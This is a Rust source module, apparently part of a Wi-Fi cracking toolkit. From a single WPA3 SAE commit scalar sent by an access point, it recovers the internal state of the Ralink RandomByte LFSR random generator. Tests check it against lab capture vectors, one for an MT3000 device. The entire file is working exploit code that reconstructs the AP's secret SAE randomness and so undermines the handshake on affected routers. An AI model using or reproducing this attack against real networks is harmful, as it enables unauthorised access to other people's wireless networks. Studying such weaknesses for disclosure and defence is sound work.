//! Recover the 32-bit RandomByte LFSR state from one AP SAE commit scalar
//! (group 19), mirrored from `wifit3.crack.state_search`.
//!
//! Every bit of rand and mask is an XOR of state bits, so `rand + mask = total`
//! is solved for the state from its lowest bit up: a linear equation per bit once
//! its carry is fixed, with a branch per unknown carry. Big integers are
//! big-endian byte vectors, matching the rest of the workspace.

use std::cmp::Ordering;
use std::sync::OnceLock;

use crate::prng::ralink_forward_stream;

/// NIST P-256 group order, big-endian.
const P256_ORDER: [u8; 32] = [
    0xff, 0xff, 0xff, 0xff, 0x00, 0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xbc, 0xe6, 0xfa, 0xad, 0xa7, 0x17, 0x9e, 0x84, 0xf3, 0xb9, 0xca, 0xc2, 0xfc, 0x63, 0x25, 0x51,
];

const STATE_BITS: usize = 32;
const SCALAR_BITS: usize = 256;
const BYTE_LEN: usize = 32;
const TOTAL_LEN: usize = 33;

type Equations = [Option<(u32, u8)>; STATE_BITS];

fn pad_left_32(bytes: &[u8]) -> Option<[u8; BYTE_LEN]> {
    if bytes.len() > BYTE_LEN {
        return None;
    }
    let mut out = [0u8; BYTE_LEN];
    out[BYTE_LEN - bytes.len()..].copy_from_slice(bytes);
    Some(out)
}

fn add_wide(left: &[u8; BYTE_LEN], right: &[u8; BYTE_LEN]) -> [u8; TOTAL_LEN] {
    let mut out = [0u8; TOTAL_LEN];
    let mut carry = 0u16;
    for index in (0..BYTE_LEN).rev() {
        let sum = u16::from(left[index]) + u16::from(right[index]) + carry;
        out[index + 1] = sum as u8;
        carry = sum >> 8;
    }
    out[0] = carry as u8;
    out
}

fn total_at_least_order(total: &[u8; TOTAL_LEN]) -> bool {
    if total[0] != 0 {
        return true;
    }
    total[1..].cmp(&P256_ORDER) != Ordering::Less
}

/// Low 256 bits of `total - P256_ORDER`; callers guarantee `total >= P256_ORDER`.
fn subtract_order_low(total: &[u8; TOTAL_LEN]) -> [u8; BYTE_LEN] {
    let mut difference = [0u8; TOTAL_LEN];
    let mut borrow = 0i16;
    for index in (0..BYTE_LEN).rev() {
        let value = i16::from(total[index + 1]) - i16::from(P256_ORDER[index]) - borrow;
        if value < 0 {
            difference[index + 1] = (value + 256) as u8;
            borrow = 1;
        } else {
            difference[index + 1] = value as u8;
            borrow = 0;
        }
    }
    difference[0] = total[0].saturating_sub(borrow as u8);
    let mut low = [0u8; BYTE_LEN];
    low.copy_from_slice(&difference[1..]);
    low
}

fn rand_and_mask_bytes(state: u32) -> ([u8; BYTE_LEN], [u8; BYTE_LEN]) {
    let stream = ralink_forward_stream(state, 2 * BYTE_LEN);
    let mut rand = [0u8; BYTE_LEN];
    let mut mask = [0u8; BYTE_LEN];
    rand.copy_from_slice(&stream[..BYTE_LEN]);
    mask.copy_from_slice(&stream[BYTE_LEN..]);
    (rand, mask)
}

/// 32 bytes of LFSR output as rand and the next 32 as mask, both big-endian bytes.
pub fn rand_and_mask(state: u32) -> (Vec<u8>, Vec<u8>) {
    let (rand, mask) = rand_and_mask_bytes(state);
    (rand.to_vec(), mask.to_vec())
}

/// `(rand + mask)` reduced like the AP's scalar: subtract the group order once
/// when the sum reaches it, truncate to 256 bits.
pub fn scalar_of(rand: &[u8], mask: &[u8]) -> Vec<u8> {
    let rand = pad_left_32(rand).unwrap_or([0u8; BYTE_LEN]);
    let mask = pad_left_32(mask).unwrap_or([0u8; BYTE_LEN]);
    let total = add_wide(&rand, &mask);
    if total_at_least_order(&total) {
        subtract_order_low(&total).to_vec()
    } else {
        total[1..].to_vec()
    }
}

fn bit_of_bytes(bytes: &[u8; BYTE_LEN], bit: usize) -> u8 {
    (bytes[BYTE_LEN - 1 - bit / 8] >> (bit % 8)) & 1
}

fn bit_of_total(total: &[u8; TOTAL_LEN], bit: usize) -> u8 {
    (total[TOTAL_LEN - 1 - bit / 8] >> (bit % 8)) & 1
}

fn coefficients() -> &'static ([u32; SCALAR_BITS], [u32; SCALAR_BITS]) {
    static COEFFICIENTS: OnceLock<([u32; SCALAR_BITS], [u32; SCALAR_BITS])> = OnceLock::new();
    COEFFICIENTS.get_or_init(|| {
        let mut columns = Vec::with_capacity(STATE_BITS);
        for state_bit in 0..STATE_BITS {
            columns.push(rand_and_mask_bytes(1u32 << state_bit));
        }
        let mut rand_coefficients = [0u32; SCALAR_BITS];
        let mut mask_coefficients = [0u32; SCALAR_BITS];
        for (state_bit, (rand, mask)) in columns.iter().enumerate() {
            for bit in 0..SCALAR_BITS {
                if bit_of_bytes(rand, bit) != 0 {
                    rand_coefficients[bit] |= 1u32 << state_bit;
                }
                if bit_of_bytes(mask, bit) != 0 {
                    mask_coefficients[bit] |= 1u32 << state_bit;
                }
            }
        }
        (rand_coefficients, mask_coefficients)
    })
}

fn add_equation(
    mut equations: Equations,
    mut coefficients: u32,
    mut value: u8,
) -> Option<Equations> {
    while coefficients != 0 {
        let pivot = 31 - coefficients.leading_zeros() as usize;
        if let Some((pivot_coefficients, pivot_value)) = equations[pivot] {
            coefficients ^= pivot_coefficients;
            value ^= pivot_value;
        } else {
            equations[pivot] = Some((coefficients, value));
            return Some(equations);
        }
    }
    if value != 0 { None } else { Some(equations) }
}

fn solve(equations: &Equations) -> u32 {
    let mut state = 0u32;
    for (pivot, equation) in equations.iter().enumerate() {
        let Some((coefficients, value)) = *equation else {
            continue;
        };
        let known_bits = coefficients & state & !(1u32 << pivot);
        let bit = u32::from(value) ^ (known_bits.count_ones() & 1);
        state |= bit << pivot;
    }
    state
}

fn search_carries(
    total: &[u8; TOTAL_LEN],
    bit: usize,
    carry: u8,
    equations: Equations,
) -> Vec<u32> {
    if equations.iter().flatten().count() == STATE_BITS {
        let state = solve(&equations);
        let (rand, mask) = rand_and_mask_bytes(state);
        if add_wide(&rand, &mask) == *total {
            return vec![state];
        }
        return Vec::new();
    }
    if bit == SCALAR_BITS {
        return Vec::new();
    }
    let total_bit = bit_of_total(total, bit);
    let (rand_coefficients, mask_coefficients) = coefficients();
    let Some(extended) =
        add_equation(equations, rand_coefficients[bit] ^ mask_coefficients[bit], total_bit ^ carry)
    else {
        return Vec::new();
    };
    if (total_bit ^ carry) != 0 {
        return search_carries(total, bit + 1, carry, extended);
    }
    let mut states = Vec::new();
    for rand_bit in 0..=1u8 {
        if let Some(guessed) = add_equation(extended, rand_coefficients[bit], rand_bit) {
            states.extend(search_carries(total, bit + 1, rand_bit, guessed));
        }
    }
    states
}

/// The RandomByte state whose stream yields `scalar`, or None if no state does.
/// `scalar` is a big-endian byte vector of at most 32 bytes.
pub fn recover_state(scalar: &[u8]) -> Option<u32> {
    let scalar = pad_left_32(scalar)?;
    let mut candidates = vec![add_wide(&scalar, &P256_ORDER)];
    if scalar.as_slice() < &P256_ORDER[..] {
        let mut plain = [0u8; TOTAL_LEN];
        plain[1..].copy_from_slice(&scalar);
        candidates.push(plain);
    }
    let empty: Equations = [None; STATE_BITS];
    for total in &candidates {
        let states = search_carries(total, 0, 0, empty);
        if let Some(&state) = states.first() {
            return Some(state);
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::prng::ralink_forward_stream;

    fn hex(bytes: &[u8]) -> String {
        bytes.iter().map(|byte| format!("{byte:02x}")).collect()
    }

    fn unhex(text: &str) -> Vec<u8> {
        (0..text.len())
            .step_by(2)
            .map(|index| u8::from_str_radix(&text[index..index + 2], 16).expect("hex"))
            .collect()
    }

    #[test]
    fn recover_state_finds_an_mt3000_state_from_its_scalar() {
        let (rand, mask) = rand_and_mask(0x1E1B_B039);
        assert_eq!(recover_state(&scalar_of(&rand, &mask)), Some(0x1E1B_B039));
    }

    #[test]
    fn lab_states_reproduce_their_capture_scalars() {
        let vectors = [
            (0x1e1b_b039u32, "a8742c2e1c72dbc804fcfc9be4d0b2142328655540df38c88086ac84415442c9"),
            (0x0ea7_6737u32, "a7eba404c4f6efea88d4ce13ab8be9fe72d994daaaeb881d683a22ebcb45d2d7"),
        ];
        for (state, scalar) in vectors {
            let (rand, mask) = rand_and_mask(state);
            assert_eq!(hex(&scalar_of(&rand, &mask)), scalar);
            assert_eq!(recover_state(&unhex(scalar)), Some(state));
        }
    }

    #[test]
    fn rand_and_mask_matches_lfsr_stream() {
        let stream = ralink_forward_stream(0xCAFE_BABE, 64);
        let (rand, mask) = rand_and_mask(0xCAFE_BABE);
        assert_eq!(rand, stream[..32]);
        assert_eq!(mask, stream[32..]);
    }

    #[test]
    fn scalar_of_handles_sums_below_and_above_the_order() {
        // Small sum well below the order.
        assert_eq!(scalar_of(&[1], &[2]), {
            let mut expected = vec![0u8; 31];
            expected.push(3);
            expected
        });
        // rand = mask = all 0xff: sum = 2^257 - 2, subtract the order once and truncate.
        let max = vec![0xffu8; 32];
        let reduced = scalar_of(&max, &max);
        // (2*(2^256 - 1) - order) mod 2^256
        let expected = unhex("00000000ffffffff00000000000000004319055258e8617b0c46353d039cdaad");
        assert_eq!(reduced, expected);
    }

    #[test]
    fn oversized_or_unmatched_scalars_are_rejected() {
        assert_eq!(recover_state(&[0u8; 33]), None);
        assert_eq!(recover_state(&unhex("01")), None);
    }
}
